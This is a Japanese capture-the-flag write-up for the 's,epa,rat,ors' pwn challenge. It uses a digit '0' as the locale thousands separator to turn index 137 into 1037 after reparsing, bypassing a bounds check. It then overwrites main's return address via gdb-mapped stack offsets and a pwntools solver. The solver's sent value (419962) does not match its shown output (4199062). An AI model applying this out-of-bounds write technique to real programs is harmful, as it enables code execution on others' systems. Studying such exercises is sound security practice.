# s,epa,rat,ors

すごく難しいけど、わかるとスッキリする面白い問題でした。

## 問題

$`2^{20}`$ の値を 1,048,576 ではなく 1.048.576 と書く文化圏もあります。

```c
int main(void) {
  char* p = setlocale(LC_NUMERIC, "pwn_IP");

  enum { N = 0x400 };
  long a[N] = {};

  size_t index;
  printf("index: ");
  fflush(stdout);
  scanf("%zu", &index);

  long value;
  printf("value: ");
  fflush(stdout);
  scanf("%ld", &value);

  if (index >= N) {
    printf("too large index: %zu\n", index);
    fflush(stdout);
    return 1;
  }

  // Use the `'` flag to format numbers with thousands separators.
  // Depending on the locale, the separator may be something other than a comma.
  char index_s[40] = {}, value_s[40] = {};
  snprintf(index_s, sizeof index_s, "%'zu", index);
  snprintf(value_s, sizeof value_s, "%'ld", value);
  printf("locale: %s\n", p);
  printf("index: %s\n", index_s);
  printf("value: %s\n", value_s);
  fflush(stdout);

  // Parse the formatted strings back into integers.
  sscanf(index_s, "%'zu", &index);
  sscanf(value_s, "%'ld", &value);

  // Safe to assign `value` to `a[inedx]`: `index < N` is already checked,
  // and `size_t` guarantees `index >= 0`. :)
  printf("debug: a[%zu] = %ld\n", index, value);
  fflush(stdout);
  a[index] = value;
}
```

## 概要

最初に`server.py`が実行され、ユーザーは`decimal_point`, `thousands_sep`, `grouping`の3つの入力を求められます。

`decimal_point`と`thousands_sep`は1文字だけ、`grouping`は`-0123456789;`のみで構成される必要があります。

これによって「ロケール」というものを設定できるようです。

※ロケール：コンピュータやソフトウェアが動作する際の言語や地域、文化的な慣習をひとまとめにして指定する設定情報

その後`chal`が実行され、ユーザーは2つの整数`index`と`value`の入力を求められます。

ただし、`index`については配列`a`のサイズである`N`(=1024)以上の値を入力することが許されません。

これらの値は設定されたロケールに基づいてセパレータ込みの文字列`index_s`と`value_s`に変換され、表示されます。

そして、これをまた`index`と`value`に逆変換し、代入文`a[index] = value;`が実行されます。

例によってwin関数はどこからも呼び出されていませんが、どうすれば実行できるのでしょうか？

## 方針

セパレータ`thousands_sep`に`0`を指定することで`index`に1024以上の値をセットする。

## 解法

### indexを設定する

main関数のリターンアドレスを書き換えてwin関数に向けるには、`index`に少なくとも1024以上の値をセットしなければいけません。（※スタックは下方向に伸びるため。）

ここで、`thousands_sep`を悪用して最終的な`index`を入力値と異なるものにしてしまうことを考えます。

`thousands_sep`は通常`,`や`.`などが想定されていると思われますが、数字をセットすることも許されます。

例えば、`thousands_sep`を`.`、`grouping`を`2`、`index`を`124`にすると、
```
124 -> 1.24 -> 124
```
となりますが、ここで`thousands_sep`を`0`に変えると、
```
124 -> 1024 -> 1024
```
となるので、1024未満の入力から1024を得ることができます。

具体的にはいくつにすればいいのでしょうか？

gdbでchalを実行して調査してみることにします。

※chalを直接実行した場合は`thousands_sep`等の入力は求められません。

```
$ gdb chal
(gdb) b *0x401598
Breakpoint 1 at 0x401598
(gdb) run
index: 1
value: 256
locale: (null)
index: 1
value: 256
debug: a[1] = 256

Breakpoint 1, 0x0000000000401598 in main ()
(gdb) x/8gx $rsp
0x7fffffffbc40: 0x0000000000000000      0x0000000000000001
0x7fffffffbc50: 0x0000000000000100      0x0000000000000000
0x7fffffffbc60: 0x0000000000000000      0x0000000000000100
0x7fffffffbc70: 0x0000000000000000      0x0000000000000000
```

main関数のreturn直前の0x401598にブレイクポイントを仕掛けて実行し、1と256を入力して、スタックポインタから64バイト分表示しています。

0x100(=256)が2つありますね。

雰囲気はなんとなくわかりましたが値を変えてもう一回実行してみましょう。

```
index: 2
value: 257
locale: (null)
index: 2
value: 257
debug: a[2] = 257

Breakpoint 1, 0x0000000000401598 in main ()
(gdb) x/8gx $rsp
0x7fffffffbc40: 0x0000000000000000      0x0000000000000002
0x7fffffffbc50: 0x0000000000000101      0x0000000000000000
0x7fffffffbc60: 0x0000000000000000      0x0000000000000000
0x7fffffffbc70: 0x0000000000000101      0x0000000000000000
```
1段目右の`0x7fffffffbc48`がindex、2段目左の`0x7fffffffbc50`がvalueで、配列`a`は3段目左の`0x7fffffffbc60`から始まるようです。

あ、それとベースポインタも確認しておきましょう。
```
(gdb) x $rbp
0x7fffffffdcc0: 0x00007fffffffdd60
```

これで必要な情報はだいたいわかりましたね。

スタックはこんな感じになるはずです。
```
↑高アドレス
----------------------
戻り先アドレス(8)
---------------------- 0x7fffffffdcc8 (rbp+8)
退避ベースポインタ(8)
---------------------- 0x7fffffffdcc0 (rbp) ←ベースポインタ
スタック破壊検知(8)
---------------------- 0x7fffffffdcb8 (rbp-8)
・・・
---------------------- 0x7fffffffdc60 (rbp-74)
a[1023]～[0] (8192)
---------------------- 0x7fffffffbc60 (rbp-8266)
・・・
---------------------- 0x7fffffffbc58 (rbp-8296)
value(8)
---------------------- 0x7fffffffbc50 (rbp-8304)
index(8)
---------------------- 0x7fffffffbc48 (rbp-8312)
・・・
---------------------- 0x7fffffffbc40 (rbp-8320) ←スタックポインタ
↓低アドレス
```

以上から、main関数のリターンアドレスを書き換えるには、aのアドレスより8296バイト上の`a[1037]`を書き換えればいいことがわかりました。

よって、
```
decimal_point> .
thousands_sep> 0
grouping> 2
index: 137
```
とすると、逆変換後の`index`が1037になるので、目標を達成することができます。

試しにvalueに0を入れてみると、
```
decimal_point> .
thousands_sep> 0
grouping> 2
index: 137
value: 0
locale: pwn_IP
index: 1037
value: 0
debug: a[1037] = 0
Segmentation fault (core dumped)
```
のようにセグメント例外で落ちていることから、戻り先の書き換えに成功していることがわかります。

### valueの値を設定する

こっちはかなり苦戦しました。

まず、win関数のアドレスを調べます。
```
s$ nm chal | grep win
0000000000401296 T win
```
0x401296(=4199062)がそのアドレスであることがわかりました。

とまぁ、ここまでは良いのですが、`value`については上限値などの入力制限はないものの、別の問題があります。

それは、`index`の入力に使用したのと同じロケールを使ってこの値を入力しなければならないことです。

419962と入力すると、41099062のように要らない0が挿入されてしまいます。

なんとかならないのでしょうか？

そういえば、`grouping`の許可文字のうち`0-9`はいいとして`-`や`;`が含まれているのはなぜでしょうか？

もっと詳しく調べる必要がありそうです。

LC_NUMERICやgroupingなどわずかなキーワードを手掛かりに調べてみると、POSIXという規格の中で、セパレータの桁数を細かく指定できることがわかりました。

|grouping|意味|
|---|---|
|3|全て3桁ごとに区切る|
|3;2|一番右だけ3桁、あとは2桁ごとに区切る|
|3;0|一番右だけ3桁、あとは区切らない|
|-1|一切区切らない|

よって、今回の問題の場合は、例えば
```
grouping> 2;4
```
とか
```
grouping> 2;0
```
とか入力すると、41099062ではなく4199062にすることができます。

この変更が先ほどの`index`の入力に影響を及ぼすことはありません。

## ソルバー

```py
from pwn import remote

HOST, PORT = "localhost", 1337
#HOST, PORT = "34.170.146.252", 12345
p = remote(HOST, PORT)

p.sendlineafter(b'> ', b'.')
p.sendlineafter(b'> ', b'0')
p.sendlineafter(b'> ', b'2;4')
p.sendlineafter(b': ', b'137')
p.sendlineafter(b': ', b'419962')

print(p.recvall(timeout=3).decode())
```
```
locale: pwn_IP
index: 1037
value: 4199062
debug: a[1037] = 4199062
Alpaca{**** REDACTED ****}
```

## その他

日本やアメリカ、中国などでは`123,456.789`のように書くのが一般的ですよね。

調べてみると、問題文にあるようにそうでない地域もあるようです。

例えばドイツ、イタリア、スペインなどでは、`.`と`,`が逆になっていて、`123.456,789`のように書くそうです。

他にも、`123 456.789`のように空白で区切ったり、`123'456.789`とか、`1,23,456.789`（3;2区切り）とかになる地域もあるんだとか。

同じ数字の表記でも文化によって違いがあるのは興味深いですね。
